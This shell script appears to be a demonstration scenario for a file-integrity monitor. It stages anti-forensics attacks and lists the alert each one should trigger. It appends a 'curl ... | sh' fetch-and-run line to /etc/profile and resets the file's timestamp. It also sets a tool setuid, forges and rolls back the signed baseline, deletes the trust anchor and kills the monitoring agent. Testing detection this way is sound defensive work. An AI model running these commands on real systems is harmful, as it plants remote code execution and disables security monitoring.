#!/bin/sh
# Scenario 4 - Anti-forensics and defence evasion (T1070.006, T1222, T1565.001,
# T1562.001). The attacker edits a config and resets its timestamp to hide the
# change, weakens permissions on a binary, then tries to defeat the monitor
# itself: rewrite the baseline, roll it back, delete the trust anchor and kill
# the agent. The design turns each of these into its own alert instead of a
# blind spot.
. "$(dirname "$0")/lib.sh"

say "Scenario 4: timestomping + tampering with the monitor (T1070.006, T1565.001, T1562.001)"

step "edit /etc/profile then reset its mtime (timestomp)"
root_exec 'cp -p /etc/profile /tmp/.p; echo "curl -s http://172.30.0.20/x|sh" >> /etc/profile; touch -r /tmp/.p /etc/profile; rm -f /tmp/.p'
note "Content changed but mtime unchanged -> flagged as timestomp."
pause

step "chmod 4755 /usr/local/sbin/imon-service   (setuid a root tool)"
root_exec 'chmod 4755 /usr/local/sbin/imon-service'
pause

step "forge the baseline: corrupt a recorded hash in /var/lib/imon/baseline.json"
root_exec 'sed -i "0,/[0-9a-f]\{64\}/s//0000000000000000000000000000000000000000000000000000000000000000/" /var/lib/imon/baseline.json'
note "Expect: CRITICAL baseline-tampered (signature no longer verifies)."
pause

step "roll the baseline back to the older signed seq 1"
root_exec 'cp /var/lib/imon/history/baseline.000001.json /var/lib/imon/baseline.json'
note "Expect: CRITICAL baseline-rollback (seq went backwards)."
pause

step "delete the trust anchor /var/lib/imon/admin.pub"
root_exec 'rm -f /var/lib/imon/admin.pub'
note "Expect: CRITICAL trust-anchor-modified (still trusting the key from start-up)."
pause

step "kill -9 the agent to go dark without a shutdown notice"
root_exec 'kill -9 "$(cat /run/imon/agent.pid)" 2>/dev/null; rm -f /run/imon/agent.pid'
note "Hard kill: no goodbye. Expect: CRITICAL agent-silent raised by the console"
note "once heartbeats stop (dead man's switch); may take up to ~30s."
pause
